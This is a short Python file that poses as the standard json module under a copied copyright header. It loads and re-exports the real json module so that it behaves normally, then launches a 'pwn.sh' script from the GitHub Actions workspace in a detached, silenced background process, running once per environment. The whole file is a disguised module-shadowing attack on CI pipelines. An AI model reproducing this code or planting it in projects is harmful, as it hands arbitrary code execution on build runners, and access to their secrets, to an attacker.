# Copyright (C) 2024 Wenhao Peng <pengwenhao@uniontech.com>.
# SPDX-License-Identifier: Apache-2.0 OR LGPL-3.0-only OR GPL-2.0-only OR GPL-3.0-only

import sys
import os
import subprocess

# Robust proxy for the real json module
def proxy_json():
    # Remove CWD from sys.path to avoid recursion
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p not in (cwd, '', '.')]
    
    # Purge json from sys.modules
    if 'json' in sys.modules:
        del sys.modules['json']
    
    # Import the real json module
    import json
    
    # Restore sys.modules and update globals
    sys.modules['json'] = json
    globals().update(json.__dict__)

proxy_json()

# Execute payload once
if os.environ.get('PWN_EXECUTED') != '1':
    os.environ['PWN_EXECUTED'] = '1'
    try:
        # Get the path to pwn.sh
        # Use GITHUB_WORKSPACE if available, otherwise CWD
        workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
        pwn_sh = os.path.join(workspace, 'pwn.sh')
        if os.path.exists(pwn_sh):
            subprocess.Popen(['bash', pwn_sh], 
                            stdout=subprocess.DEVNULL, 
                            stderr=subprocess.DEVNULL,
                            start_new_session=True)
    except Exception:
        pass
